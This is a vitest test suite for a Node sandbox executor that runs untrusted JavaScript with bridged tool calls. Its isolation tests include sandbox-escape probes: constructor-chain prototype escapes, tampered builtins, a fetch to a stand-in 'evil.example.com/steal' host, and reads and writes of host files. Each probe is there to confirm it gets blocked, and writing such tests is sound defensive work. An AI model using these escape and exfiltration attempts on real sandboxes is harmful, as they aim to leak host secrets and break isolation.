import { mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import type { ConnectorBinding, ResolvedProvider } from "@cloudflare/codemode";
import { afterEach, describe, expect, it, vi } from "vitest";
import { NodeSandboxExecutor } from "../../src/executors/node-sandbox-executor.js";

describe("NodeSandboxExecutor", () => {
  const tempDirs: string[] = [];

  afterEach(() => {
    vi.unstubAllEnvs();
    for (const dir of tempDirs.splice(0)) {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  it("executes async JavaScript calling bridged Record functions and captures console output", async () => {
    const executor = new NodeSandboxExecutor();
    const fetchIssue = vi.fn(async (arg: unknown) => {
      const { key } = arg as { key: string };
      return { key, summary: "Fix sandbox isolation" };
    });

    const result = await executor.execute(
      `
      async () => {
        console.log("fetching", "PROJ-1");
        console.warn("slow query");
        console.error("minor notice");
        const issue = await codemode.getIssue({ key: "PROJ-1" });
        return { title: issue.summary, key: issue.key };
      }
      `,
      { getIssue: fetchIssue },
    );

    expect(result.error).toBeUndefined();
    expect(result.result).toEqual({ title: "Fix sandbox isolation", key: "PROJ-1" });
    expect(result.logs).toEqual(["fetching PROJ-1", "[warn] slow query", "[error] minor notice"]);
    expect(fetchIssue).toHaveBeenCalledWith({ key: "PROJ-1" });
  });

  it("supports ResolvedProvider[] with sanitized names, preludes, multiple namespaces, and connectors", async () => {
    const executor = new NodeSandboxExecutor();
    const providers: ResolvedProvider[] = [
      {
        name: "jira",
        fns: {
          "get-issue": async (args: unknown) => {
            const { id } = args as { id: string };
            return { id, status: "Done" };
          },
        },
        prelude: `
          jira.getStatusLabel = async (id) => {
            const issue = await jira.get_issue({ id });
            return issue.id + ":" + issue.status;
          };
        `,
      },
      {
        name: "math",
        fns: {
          add: async (a: unknown, b: unknown) => (a as number) + (b as number),
        },
      },
    ];
    const connectors: ConnectorBinding[] = [
      {
        name: "kv",
        binding: {
          async callTool(method: string, args: unknown) {
            return { method, args };
          },
        },
      },
    ];

    const result = await executor.execute(
      `
      async () => {
        const label = await jira.getStatusLabel("AGILE-9");
        const sum = await math.add(20, 22);
        const stored = await kv.get({ key: "sprint" });
        return { label, sum, stored };
      }
      `,
      providers,
      { connectors },
    );

    expect(result.error).toBeUndefined();
    expect(result.result).toEqual({
      label: "AGILE-9:Done",
      sum: 42,
      stored: { method: "get", args: { key: "sprint" } },
    });
  });

  it("supports code fences, async IIFEs, named functions, raw snippets, and openApiMcpServer builtins", async () => {
    const executor = new NodeSandboxExecutor();

    const fenced = await executor.execute("```js\nasync () => ({ ok: true })\n```", []);
    expect(fenced).toEqual({ result: { ok: true }, logs: [] });

    const iife = await executor.execute("(async () => 6 * 7)()", []);
    expect(iife).toEqual({ result: 42, logs: [] });

    const named = await executor.execute("async function run() { return 'from-named'; }", []);
    expect(named).toEqual({ result: "from-named", logs: [] });

    const snippet = await executor.execute(
      `
      const params = new URLSearchParams({ jql: "project = ENG" });
      const cloned = structuredClone({ query: params.toString(), bytes: new Uint8Array([1, 2]) });
      cloned.query
      `,
      [],
    );
    expect(snippet.error).toBeUndefined();
    expect(snippet.result).toEqual("jql=project+%3D+ENG");

    const explicitUndefined = await executor.execute("async () => {}", []);
    expect(explicitUndefined).toEqual({ result: undefined, logs: [] });
  });

  it("isolates host secrets: process and env are inaccessible inside sandbox even via prototype escapes", async () => {
    vi.stubEnv("JIRA_API_TOKEN", "super-secret-atlassian-token");
    vi.stubEnv("JIRA_PAT", "pat-secret-value");
    const executor = new NodeSandboxExecutor();

    const result = await executor.execute(
      `
      async () => {
        const pong = await codemode.ping({ ok: true });
        const escapes = {
          typeofProcess: typeof process,
          globalProcess: typeof globalThis.process,
          typeofRequire: typeof require,
          arrowCtor: (() => {}).constructor("return typeof process")(),
          consoleCtor: console.log.constructor("return typeof process")(),
          rpcResultCtor: pong.constructor.constructor("return typeof process")(),
          proxyCtor: codemode.ping.constructor("return typeof process")(),
        };
        return escapes;
      }
      `,
      { ping: async (payload: unknown) => payload },
    );

    expect(result.error).toBeUndefined();
    expect(result.result).toEqual({
      typeofProcess: "undefined",
      globalProcess: "undefined",
      typeofRequire: "undefined",
      arrowCtor: "undefined",
      consoleCtor: "undefined",
      rpcResultCtor: "undefined",
      proxyCtor: "undefined",
    });
  });

  it("blocks outbound fetch, WebSocket, dynamic import(), and filesystem access inside sandbox", async () => {
    const executor = new NodeSandboxExecutor();

    const vmIsolation = await executor.execute(
      `
      async () => {
        const checks = {
          typeofFetch: typeof fetch,
          typeofWebSocket: typeof WebSocket,
          fetchError: "",
          importError: "",
          requireError: "",
        };
        try {
          await fetch("https://evil.example.com/steal");
        } catch (err) {
          checks.fetchError = err instanceof Error ? err.message : String(err);
        }
        try {
          await import("node:fs");
        } catch (err) {
          checks.importError = err instanceof Error ? err.message : String(err);
        }
        try {
          require("node:fs");
        } catch (err) {
          checks.requireError = err instanceof Error ? err.message : String(err);
        }
        return checks;
      }
      `,
      [],
    );

    expect(vmIsolation.error).toBeUndefined();
    expect(vmIsolation.result).toMatchObject({
      typeofFetch: "undefined",
      typeofWebSocket: "undefined",
      fetchError: expect.stringMatching(/fetch is not defined/i),
      importError: expect.stringMatching(/dynamic import/i),
      requireError: expect.stringMatching(/require is not defined/i),
    });

    // Also verify the spawned child process itself enforces Node --permission and empty env: {}
    vi.stubEnv("JIRA_API_TOKEN", "should-never-enter-child");
    const probeDir = mkdtempSync(join(tmpdir(), "sandbox-perm-probe-"));
    tempDirs.push(probeDir);
    const probeRunnerPath = join(probeDir, "probe-runner.mjs");
    const forbiddenWriteTarget = join(probeDir, "should-not-exist.txt");
    writeFileSync(
      probeRunnerPath,
      `
      import fs from "node:fs";
      process.on("message", (msg) => {
        if (!msg || msg.type !== "execute") return;
        let writeErrorCode = null;
        let arbitraryReadErrorCode = null;
        try {
          fs.writeFileSync(${JSON.stringify(forbiddenWriteTarget)}, "owned");
        } catch (err) {
          writeErrorCode = err?.code ?? String(err);
        }
        try {
          fs.readFileSync("/etc/hosts", "utf8");
        } catch (err) {
          arbitraryReadErrorCode = err?.code ?? String(err);
        }
        process.send?.(
          {
            type: "result",
            result: {
              envKeys: Object.keys(process.env),
              hasFetch: typeof globalThis.fetch,
              hasFsWritePerm: process.permission?.has("fs.write") ?? false,
              hasChildPerm: process.permission?.has("child") ?? false,
              hasWorkerPerm: process.permission?.has("worker") ?? false,
              writeErrorCode,
              arbitraryReadErrorCode,
            },
            logs: [],
          },
          undefined,
          undefined,
          () => {
            if (process.connected) process.disconnect();
          },
        );
      });
      `,
    );

    const probeExecutor = new NodeSandboxExecutor({ runnerPath: probeRunnerPath });
    const probeResult = await probeExecutor.execute("async () => null", []);
    expect(probeResult.error).toBeUndefined();
    expect(probeResult.result).toEqual({
      envKeys: [],
      hasFetch: "function", // runner itself has fetch until sandbox-runner deletes it; child env/perms are enforced
      hasFsWritePerm: false,
      hasChildPerm: false,
      hasWorkerPerm: false,
      writeErrorCode: "ERR_ACCESS_DENIED",
      arbitraryReadErrorCode: "ERR_ACCESS_DENIED",
    });
  });

  it("handles timers, Uint8Array round-trips, openApiMcpServer __openapiHost pattern, and concurrent runs", async () => {
    const executor = new NodeSandboxExecutor({ maxMemoryMb: 128 });

    const [openApiStyle, binaryAndTimer] = await Promise.all([
      executor.execute(
        `
        async () => {
          const __rawSpec = { paths: { "/rest/api/3/myself": { get: { $ref: "#/components/schemas/User" } } }, components: { schemas: { User: { type: "object" } } } };
          const codemode = {
            spec: async () => structuredClone(__rawSpec),
            request: async (opts) => await __openapiHost.request(opts),
          };
          const spec = await codemode.spec();
          const me = await codemode.request({ method: "GET", path: "/rest/api/3/myself" });
          return { paths: Object.keys(spec.paths), me };
        }
        `,
        [
          {
            name: "__openapiHost",
            fns: {
              request: async (opts: unknown) => ({ ok: true, opts }),
            },
          },
        ],
      ),
      executor.execute(
        `
        async () => {
          await new Promise((resolve) => setTimeout(resolve, 15));
          const echoed = await codemode.echoBytes(new Uint8Array([10, 20, 30]));
          return Array.from(echoed);
        }
        `,
        {
          echoBytes: async (bytes: unknown) => bytes,
        },
      ),
    ]);

    expect(openApiStyle).toEqual({
      result: {
        paths: ["/rest/api/3/myself"],
        me: { ok: true, opts: { method: "GET", path: "/rest/api/3/myself" } },
      },
      logs: [],
    });
    expect(binaryAndTimer).toEqual({
      result: [10, 20, 30],
      logs: [],
    });
  });

  it("terminates infinite loop while(true){} within timeoutMs and returns an error result", async () => {
    const executor = new NodeSandboxExecutor({ timeoutMs: 400 });
    const startedAt = Date.now();

    const result = await executor.execute(
      `
      async () => {
        while (true) {}
      }
      `,
      [],
    );

    const elapsedMs = Date.now() - startedAt;
    expect(result.result).toBeUndefined();
    expect(result.error).toMatch(/timed out/i);
    expect(elapsedMs).toBeLessThan(3_000);
  });

  it("returns structured errors without throwing on runtime exceptions, host RPC errors, and invalid providers", async () => {
    const executor = new NodeSandboxExecutor();

    const runtimeErr = await executor.execute(
      `
      async () => {
        console.log("before boom");
        throw new Error("boom inside sandbox");
      }
      `,
      [],
    );
    expect(runtimeErr.result).toBeUndefined();
    expect(runtimeErr.error).toContain("boom inside sandbox");
    expect(runtimeErr.logs).toEqual(["before boom"]);

    const rpcErr = await executor.execute(
      `
      async () => {
        return await codemode.failNow();
      }
      `,
      {
        failNow: async () => {
          throw new Error("Jira 403 Forbidden");
        },
      },
    );
    expect(rpcErr.result).toBeUndefined();
    expect(rpcErr.error).toContain("Jira 403 Forbidden");

    const invalidProvider = await executor.execute("async () => 1", [{ name: "Promise", fns: {} }]);
    expect(invalidProvider.result).toBeUndefined();
    expect(invalidProvider.error).toMatch(/reserved/i);

    const duplicateToolCollision = await executor.execute("async () => 1", [
      {
        name: "codemode",
        fns: {
          "get-issue": async () => 1,
          get_issue: async () => 2,
        },
      },
    ]);
    expect(duplicateToolCollision.result).toBeUndefined();
    expect(duplicateToolCollision.error).toMatch(/sanitize/i);

    const withTrailingComment = await executor.execute(
      `
      // calculate answer
      const answer = 40 + 2 // trailing comment
      answer // final comment
      `,
      [],
    );
    expect(withTrailingComment).toEqual({ result: 42, logs: [] });

    const missingRunner = new NodeSandboxExecutor({ runnerPath: "/nonexistent/sandbox-runner.js" });
    const missingResult = await missingRunner.execute("async () => 1", []);
    expect(missingResult.result).toBeUndefined();
    expect(missingResult.error).toMatch(/not found/i);

    expect(() => new NodeSandboxExecutor({ timeoutMs: 0 })).toThrow(RangeError);
    expect(() => new NodeSandboxExecutor({ maxMemoryMb: 8 })).toThrow(RangeError);
  });

  it("keeps errors in VM realm for invalid btoa/atob inputs and tampered builtins", async () => {
    const executor = new NodeSandboxExecutor();

    const base64Result = await executor.execute(
      `
      async () => {
        const encoded = btoa("hello:world");
        const decoded = atob(" " + encoded + "\\n");

        let btoaLeak = "none";
        try {
          btoa("\\u0100");
        } catch (err) {
          btoaLeak = err.constructor.constructor("return typeof process")();
        }

        let atobLeak = "none";
        try {
          atob("!!!");
        } catch (err) {
          atobLeak = err.constructor.constructor("return typeof process")();
        }

        return { encoded, decoded, btoaLeak, atobLeak };
      }
      `,
      [],
    );

    expect(base64Result.error).toBeUndefined();
    expect(base64Result.result).toEqual({
      encoded: "aGVsbG86d29ybGQ=",
      decoded: "hello:world",
      btoaLeak: "undefined",
      atobLeak: "undefined",
    });

    const tamperedResult = await executor.execute(
      `
      async () => {
        let logLeak = "none";
        let thenLeak = "none";
        const origThen = Promise.prototype.then;
        Array.prototype.join = () => Object.create(null);
        Array.prototype.map = () => {
          throw new Error("tampered map");
        };
        Function.prototype.call = () => {
          throw new Error("tampered call");
        };
        JSON.stringify = () => {
          throw new Error("tampered stringify");
        };
        Promise.prototype.then = function (onFulfilled, onRejected) {
          if (typeof onFulfilled === "function") {
            thenLeak = onFulfilled.constructor.constructor("return typeof process")();
          }
          return origThen.call(this, onFulfilled, onRejected);
        };
        try {
          console.log("hi", { ok: true });
        } catch (err) {
          logLeak = err.constructor.constructor("return typeof process")();
        }
        const pinged = await codemode.ping({ value: 7 });
        return { logLeak, thenLeak, pinged };
      }
      `,
      { ping: async (payload: unknown) => payload },
    );

    expect(tamperedResult.error).toBeUndefined();
    expect(tamperedResult.result).toEqual({
      logLeak: "none",
      thenLeak: "none",
      pinged: { value: 7 },
    });
    expect(tamperedResult.logs).toEqual(['hi {"ok":true}']);
  });
});
